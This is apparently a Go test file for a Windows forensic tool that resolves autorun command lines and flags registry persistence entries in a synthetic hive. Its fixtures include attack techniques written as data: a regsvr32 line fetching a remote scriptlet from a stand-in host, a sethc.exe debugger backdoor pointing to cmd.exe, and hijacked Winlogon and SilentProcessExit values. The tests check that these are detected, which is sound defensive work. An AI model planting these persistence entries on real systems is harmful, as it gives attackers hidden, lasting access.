package persist

import (
	"testing"
	"time"

	"github.com/maxb1906/scelle/internal/regf"
	"github.com/maxb1906/scelle/internal/regf/regftest"
	"github.com/maxb1906/scelle/internal/regview"
	"github.com/maxb1906/scelle/internal/timeline"
)

func TestResolve(t *testing.T) {
	vars := UserVars(map[string]string{"SystemRoot": `C:\Windows`}, `C:\Users\bob`)
	exists := func(p string) bool { return p == `C:\Windows\System32\rundll32.exe` }
	cases := []struct{ cmd, image, payload string }{
		{`"C:\Program Files\App\app.exe" -min`, `C:\Program Files\App\app.exe`, ""},
		{`C:\Program Files\App\app.exe -min`, `C:\Program Files\App\app.exe`, ""},
		{`%APPDATA%\upd.exe`, `C:\Users\bob\AppData\Roaming\upd.exe`, ""},
		{`rundll32.exe %LOCALAPPDATA%\x.dll,Start`, `C:\Windows\System32\rundll32.exe`, `C:\Users\bob\AppData\Local\x.dll`},
		{`\SystemRoot\System32\drivers\evil.sys`, `C:\Windows\System32\drivers\evil.sys`, ""},
		{`system32\drivers\acpi.sys`, `C:\Windows\system32\drivers\acpi.sys`, ""},
		{`\??\C:\Temp\drv.sys`, `C:\Temp\drv.sys`, ""},
		{`regsvr32 /s /i:http://x/a.sct scrobj.dll`, `regsvr32`, `http://x/a.sct`},
	}
	for _, c := range cases {
		img, pl := Resolve(c.cmd, vars, exists)
		if img != c.image || pl != c.payload {
			t.Errorf("%q → %q / %q, want %q / %q", c.cmd, img, pl, c.image, c.payload)
		}
	}
}

func TestRegistryEntries(t *testing.T) {
	lw := time.Date(2026, 11, 25, 9, 0, 0, 0, time.UTC)
	hive := regftest.Build(&regftest.Node{Name: "ROOT", Children: []*regftest.Node{
		{Name: "Microsoft", Children: []*regftest.Node{
			{Name: "Windows", Children: []*regftest.Node{{Name: "CurrentVersion", Children: []*regftest.Node{
				{Name: "Run", LastWrite: lw, Values: []regftest.Val{regftest.SZ("Updater", `%APPDATA%\upd.exe -q`)}},
				{Name: "RunOnceEx", Children: []*regftest.Node{{Name: "0001", Values: []regftest.Val{regftest.SZ("x", `C:\a.exe`)}}}},
			}}}},
			{Name: "Windows NT", Children: []*regftest.Node{{Name: "CurrentVersion", Children: []*regftest.Node{
				{Name: "Winlogon", Values: []regftest.Val{regftest.SZ("Userinit", `C:\Windows\system32\userinit.exe,C:\Users\Public\x.exe`), regftest.SZ("Shell", "explorer.exe")}},
				{Name: "Image File Execution Options", Children: []*regftest.Node{
					{Name: "sethc.exe", Values: []regftest.Val{regftest.SZ("Debugger", `C:\Windows\System32\cmd.exe`)}},
					{Name: "notepad.exe", Values: []regftest.Val{regftest.DWORD("GlobalFlag", 0x200)}},
				}},
				{Name: "SilentProcessExit", Children: []*regftest.Node{{Name: "notepad.exe", Values: []regftest.Val{regftest.SZ("MonitorProcess", `C:\Temp\m.exe`)}}}},
			}}}},
		}},
	}})
	h, _ := regf.Open(hive)
	root, err := regview.FromHive(h)
	if err != nil {
		t.Fatal(err)
	}
	es := RegistryEntries(Hive{Software: root, Label: `HKLM\SOFTWARE`, Machine: true,
		Vars: UserVars(map[string]string{"SystemRoot": `C:\Windows`}, `C:\Users\bob`)})
	got := map[string]Entry{}
	for _, e := range es {
		Evaluate(&e, false)
		got[e.Mechanism+"/"+e.Name] = e
	}
	run, ok := got["run/Updater"]
	if !ok || run.Image != `C:\Users\bob\AppData\Roaming\upd.exe` || !run.LastWrite.Equal(lw) {
		t.Fatalf("run entry: %+v", run)
	}
	if run.Marking != timeline.ToCheck {
		t.Errorf("run marking %s %v", run.Marking, run.Reasons)
	}
	for _, k := range []string{"winlogon/Userinit", "ifeo_debugger/sethc.exe", "silent_process_exit/notepad.exe"} {
		if got[k].Marking != timeline.Suspicious {
			t.Errorf("%s: %s %v", k, got[k].Marking, got[k].Reasons)
		}
	}
	if _, ok := got["winlogon/Shell"]; !ok || got["winlogon/Shell"].Marking == timeline.Suspicious {
		t.Error("default shell flagged")
	}
	if _, ok := got["runonceex/x"]; !ok {
		t.Error("RunOnceEx missing")
	}
	if _, ok := got["ifeo_globalflag/notepad.exe"]; !ok {
		t.Error("GlobalFlag missing")
	}
}
